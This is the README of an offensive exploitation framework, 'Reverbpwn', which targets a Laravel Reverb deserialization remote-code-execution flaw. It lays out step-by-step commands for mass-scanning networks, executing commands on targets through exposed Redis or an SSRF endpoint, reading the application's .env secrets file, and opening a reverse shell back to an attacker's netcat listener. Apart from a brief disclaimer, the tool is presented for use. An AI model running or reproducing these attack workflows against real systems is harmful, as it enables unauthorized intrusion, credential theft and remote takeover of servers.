# Reverbpwn - CVE-2026-23524 Exploitation Framework

Professional penetration testing framework for Laravel Reverb Insecure Deserialization vulnerability.

##  Features

- **Multi-threaded Scanner** - Detect vulnerable Reverb installations
- **Direct Redis Exploitation** - Attack via exposed Redis servers
- **SSRF-based Exploitation** - Leverage SSRF to reach internal Redis
- **Reverse Shell Generator** - Multiple shell types (bash, nc, python, php, perl)
- **Real-time Progress** - Thread-safe operations with progress tracking
- **Flexible Output** - Save results for later analysis

##  Installation

```bash
cd ~/mytools/entot-laravel/reverb
pip3 install -r requirements.txt
```

##  Usage

### Scanner Mode

Scan single target:
```bash
python3 Reverbpwn.py -S -t 192.168.1.100 -v
```

Scan CIDR range:
```bash
python3 Reverbpwn.py -S -r 192.168.1.0/24 -T 20 -o results.txt
```

### Direct Redis Attack

Basic exploitation:
```bash
python3 Reverbpwn.py --redis-host 192.168.1.100 -c "whoami"
```

With custom channel:
```bash
python3 Reverbpwn.py --redis-host 192.168.1.100 --channel reverb:server:main -c "id"
```

### SSRF Exploitation

Exploit via SSRF:
```bash
python3 Reverbpwn.py --ssrf-url "http://target.com/fetch?url=" -c "id"
```

### Reverse Shell

Generate reverse shell:
```bash
python3 Reverbpwn.py --lhost 10.0.0.1 --lport 4444 --shell-type bash
```

Available shell types: `bash`, `nc`, `python`, `php`, `perl`

##  Vulnerability Details

**CVE-2026-23524** - Laravel Reverb Insecure Deserialization RCE

- **Affected Versions**: Reverb <= 1.6.3
- **Impact**: Remote Code Execution
- **Vector**: Redis PubSub deserialization without proper validation
- **CVSS Score**: 9.8 (Critical)

### Attack Requirements

1. Reverb horizontal scaling enabled (`REVERB_SCALING_ENABLED=true`)
2. Access to Redis (direct or via SSRF)
3. Knowledge of PubSub channel names

##  Project Structure

```
reverb/
 Reverbpwn.py          # Main CLI entry point
 requirements.txt      # Dependencies
 core/
    scanner.py        # Vulnerability scanner
    exploit_engine.py # Exploitation orchestrator
 exploit/
    redis_direct.py   # Direct Redis attacks
    redis_ssrf.py     # SSRF-based attacks
 shell/
    reverse_shell.py  # Shell generator
 utils/
     logger.py         # Colored logging
     network.py        # Network utilities
     encoder.py        # Payload encoding
     gopher.py         # Gopher URL generation
```

##  Examples

### Full Exploitation Workflow

1. **Scan for targets**:
```bash
python3 Reverbpwn.py -S -r 10.0.0.0/24 -o targets.txt
```

2. **Test Redis access**:
```bash
python3 Reverbpwn.py --redis-host 10.0.0.100 -v
```

3. **Execute command**:
```bash
python3 Reverbpwn.py --redis-host 10.0.0.100 -c "cat /var/www/.env"
```

4. **Get reverse shell**:
```bash
# On attacker machine
nc -lvnp 4444

# Generate and execute
python3 Reverbpwn.py --redis-host 10.0.0.100 --lhost <your-ip> --lport 4444
```

##  Development Status

Framework based on CVE-2026-23524 research with architecture inspired by Livepyre.

**Current Status**:
-  Project structure
-  Scanner module
-  Redis direct attack skeleton
-  SSRF attack skeleton  
-  Reverse shell generator
-  Utility modules
-  Gadget chain integration (in progress)
-  Payload generation (in progress)
-  Post-exploitation modules (planned)

##  Credits

- **Research**: CVE-2026-23524 analysis by security community
- **Framework**: Persephrak CyberSecurity Team
- **Inspiration**: Livepyre exploitation framework

##  Disclaimer

This tool is for authorized security testing only. Users are responsible for compliance with applicable laws and regulations.

---

**Version**: 1.0.0  
**Date**: February 14, 2026
